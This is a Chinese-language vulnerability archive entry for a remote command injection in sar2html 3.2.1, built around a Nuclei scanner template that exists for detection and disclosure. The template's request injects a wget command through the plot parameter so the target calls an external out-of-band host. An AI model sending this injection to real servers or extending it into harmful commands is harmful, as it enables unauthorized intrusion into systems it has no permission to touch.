---
title: 'sar2html-rce: sar2html 3.2.1 - Remote Command Injection'
cve: ''
severity: 高危
type: ''
vendor: cemtan
product: sar2html
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sar2html-rce.yaml
biupoc_url: https://poc.biu.life/ti/1QnhSnLTlIh1QviXd57oSjzUmmq_VWoZVs_OH0nYqK-huw9OjClLwGKtFM1WOX7AqVDyO9AZyCf6pdKxp5Qm7wKAF8cVmXOf-A
references:
- https://www.exploit-db.com/exploits/47204
- https://www.exploit-db.com/exploits/49344
- https://nvd.nist.gov/vuln/detail/CVE-2025-34030
- https://www.nmmapper.com/st/exploitdetails/47204/41579/sar2html-321-remote-command-execution/
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=32837
- https://infosecwriteups.com/sar-cve-2019-12454-in-sar2html-and-a-writable-cron-script-that-got-me-root-offsec-pg-0b4f8a17ca82
- https://github.com/advisories/GHSA-f9p6-9wvr-9crm
- https://www.fortiguard.com/encyclopedia/ips/48624
- https://s4e.io/tools/sar2html-remote-code-execution
- https://www.idappcom.com/db/?19872
---

# sar2html-rce: sar2html 3.2.1 - Remote Command Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1QnhSnLTlIh1QviXd57oSjzUmmq_VWoZVs_OH0nYqK-huw9OjClLwGKtFM1WOX7AqVDyO9AZyCf6pdKxp5Qm7wKAF8cVmXOf-A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：sar2html
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SAR2HTML could allow a remote attacker to execute arbitrary commands on the system via a command injection flaw in the index.php script. By sending specially-crafted commands, an attacker could exploit this vulnerability to execute arbitrary commands on the system.

## PoC

```yaml
id: sar2html-rce

info:
  name: sar2html 3.2.1 - Remote Command Injection
  author: gy741
  severity: critical
  description: |
    SAR2HTML could allow a remote attacker to execute arbitrary commands on the system via a command injection flaw in the index.php script. By sending specially-crafted commands, an attacker could exploit this vulnerability to execute arbitrary commands on the system.
  reference:
    - https://www.exploit-db.com/exploits/49344
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 1
  tags: sar2html,rce,oast,edb,vuln

http:
  - raw:
      - |
        GET /index.php?plot=;wget%20http://{{interactsh-url}} HTTP/1.1
        Host: {{Hostname}}
        Accept: */*

    matchers:
      - type: word
        part: interactsh_protocol # Confirms the HTTP Interaction
        words:
          - "http"
# digest: 4a0a00473045022100d281563446b6b982e679b892da78e86abe6d2d16147d2eb7072a2fb74f452488022027413fe9bd7876b50b35da5a575c41a12b122070598fa6315d2097e2a386a673:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sar2html-rce-sar2html-3-2-1-remote-command-injection.yaml`](../../pocs/2025/2025_sar2html-rce-sar2html-3-2-1-remote-command-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sar2html-rce.yaml
- https://www.exploit-db.com/exploits/47204
- https://www.exploit-db.com/exploits/49344
- https://nvd.nist.gov/vuln/detail/CVE-2025-34030
- https://www.nmmapper.com/st/exploitdetails/47204/41579/sar2html-321-remote-command-execution/
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=32837
- https://infosecwriteups.com/sar-cve-2019-12454-in-sar2html-and-a-writable-cron-script-that-got-me-root-offsec-pg-0b4f8a17ca82
- https://github.com/advisories/GHSA-f9p6-9wvr-9crm
- https://www.fortiguard.com/encyclopedia/ips/48624
- https://s4e.io/tools/sar2html-remote-code-execution
- https://www.idappcom.com/db/?19872
